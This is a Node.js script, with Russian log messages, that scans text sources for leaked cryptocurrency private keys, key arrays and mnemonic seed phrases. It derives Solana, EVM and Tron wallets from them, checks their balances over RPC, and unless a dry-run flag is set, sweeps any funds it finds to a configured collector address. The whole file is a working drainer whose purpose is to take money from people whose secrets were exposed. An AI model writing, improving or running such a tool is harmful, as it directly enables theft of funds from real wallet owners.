const fs = require('fs');
const { Connection, Keypair, SystemProgram } = require('@solana/web3.js');
const bs58 = require('bs58').default;
const cfg = require('./src/config');
process.on('unhandledRejection', e => console.error('unhandled:', e && e.message || e));
fs.mkdirSync('data', { recursive: true });
const { extract } = require('./src/extract');
const { fromSecret, fromArray, fromMnemonic } = require('./src/derive');
const { sweep } = require('./src/sweep');
const evm = require('./src/evm');
const tron = require('./src/tron');
const store = require('./src/store');
const sources = require('./src/sources');

const SOL_ALL = 'data/sol_all.jsonl';
const SOL_CAND = 'data/sol_cand.jsonl';
const EVM_ALL = 'data/evm_all.jsonl';
const EVM_CAND = 'data/evm_cand.jsonl';

async function pool(items, n, worker) {
  const q = [...items];
  await Promise.all(Array.from({ length: n }, async () => { while (q.length) await worker(q.shift()); }));
}

async function scanSol() {
  const seen = store.load();
  const addrs = new Map();
  let scanned = 0;
  const push = kp => { const a = kp.publicKey.toBase58(); if (a !== cfg.collector && !addrs.has(a)) addrs.set(a, kp); };
  for await (const item of sources.solStream()) {
    scanned++;
    const { keys, arrays, mnemonics } = extract(item.text);
    for (const k of keys) for (const kp of fromSecret(k)) push(kp);
    for (const a of arrays) for (const kp of fromArray(a)) push(kp);
    for (const m of mnemonics) for (const kp of fromMnemonic(m)) push(kp);
    if (scanned % 30 === 0) console.log(`sol скан ${scanned}, адресов ${addrs.size}`);
  }
  const lines = [...addrs.entries()].filter(([a]) => !seen.has(a)).map(([a, kp]) => JSON.stringify({ addr: a, sk: bs58.encode(kp.secretKey) }));
  fs.writeFileSync(SOL_CAND, lines.join('\n'));
  fs.appendFileSync(SOL_ALL, lines.map(l => l + '\n').join(''));
  console.log(`sol скан: источников ${scanned}, новых ${lines.length}`);
}

async function checkSol() {
  const conn = new Connection(cfg.rpc, 'confirmed');
  const seen = store.load();
  const lines = [fs.readFileSync(SOL_ALL, 'utf8'), fs.readFileSync(SOL_CAND, 'utf8')].join('\n').split('\n').filter(Boolean);
  const by = new Map(); for (const l of lines) { const c = JSON.parse(l); if (!by.has(c.addr)) by.set(c.addr, c); }
  const items = [...by.values()].filter(c => !seen.has(c.addr));
  console.log(`sol проверка: ${items.length} | порог ${cfg.minLamports} | dry ${cfg.dryRun}`);
  let done = 0, hits = 0, total = 0;
  await pool(items, cfg.concurrency, async (c) => {
    seen.add(c.addr);
    try {
      const kp = Keypair.fromSecretKey(Uint8Array.from(bs58.decode(c.sk)));
      const acct = await conn.getAccountInfo(kp.publicKey, 'confirmed');
      if (acct && acct.owner.equals(SystemProgram.programId) && acct.data.length === 0 && acct.lamports >= cfg.minLamports) {
        hits++; total += acct.lamports;
        const rec = { ts: Date.now(), addr: c.addr, lamports: acct.lamports, sk: c.sk, sig: null };
        if (!cfg.dryRun) { try { rec.sig = await sweep(conn, kp, acct.lamports, cfg); } catch (e) { rec.error = e.message; } }
        store.found(rec);
        console.log(`SOL HIT ${c.addr} ${acct.lamports / 1e9} ${rec.sig ? 'swept ' + rec.sig : rec.error || 'dry'}`);
      }
    } catch (_) {}
    done++; if (done % 25 === 0) store.save(seen);
    await new Promise(z => setTimeout(z, 40));
  });
  store.save(seen);
  console.log(`sol итого: проверено ${done}, целей ${hits}, ${(total / 1e9).toFixed(6)} SOL`);
}

async function scanEvm() {
  const exist = store.load('evm_');
  const addrs = new Map();
  let scanned = 0;
  for await (const item of sources.evmStream()) {
    scanned++;
    for (const h of extract(item.text).hex) { const a = evm.addressOf(h); if (a && a !== cfg.collectorEvm && !addrs.has(a)) addrs.set(a, h); }
    if (scanned % 30 === 0) console.log(`evm скан ${scanned}, адресов ${addrs.size}`);
  }
  const lines = [...addrs.entries()].filter(([a]) => !exist.has(a)).map(([a, pk]) => JSON.stringify({ addr: a, pk }));
  fs.writeFileSync(EVM_CAND, lines.join('\n'));
  fs.appendFileSync(EVM_ALL, lines.map(l => l + '\n').join(''));
  console.log(`evm скан: источников ${scanned}, новых ${lines.length}`);
}

async function checkEvm() {
  const seen = store.load('evm_');
  const lines = (() => { try { return [fs.readFileSync(EVM_ALL, 'utf8'), fs.readFileSync(EVM_CAND, 'utf8')].join('\n').split('\n').filter(Boolean); } catch (_) { return []; } })();
  const by = new Map(); for (const l of lines) { const c = JSON.parse(l); if (!by.has(c.addr)) by.set(c.addr, c); }
  const items = [...by.values()].filter(c => !seen.has(c.addr));
  console.log(`evm проверка: ${items.length} | dry ${cfg.dryRun} | сборщик ${cfg.collectorEvm}`);
  let done = 0, hits = 0;
  await pool(items, cfg.concurrency, async (c) => {
    seen.add(c.addr);
    try {
      const r = await evm.checkAndSweep(c.pk, cfg.dryRun);
      const funded = r.out.filter(o => o.bal);
      await new Promise(z => setTimeout(z, 120));
      const t = await tron.checkAndSweep(c.pk, cfg.dryRun);
      if (t && (BigInt(t.bal) > 0n || t.usdt !== '0')) funded.push(t);
      if (funded.length) {
        hits++;
        store.found({ ts: Date.now(), ...r, tron: t }, 'evm_');
        console.log(`HIT ${r.addr}`, JSON.stringify(funded));
      }
    } catch (_) {}
    done++; if (done % 25 === 0) store.save(seen, 'evm_');
  });
  store.save(seen, 'evm_');
  console.log(`evm итого: проверено ${done}, целей ${hits}`);
}

const [cmd, arg] = process.argv.slice(2);
const map = { 'scan-sol': scanSol, 'check-sol': checkSol, 'scan-evm': scanEvm, 'check-evm': checkEvm };
(map[cmd] || scanSol)().catch(e => { console.error(e); process.exit(1); });
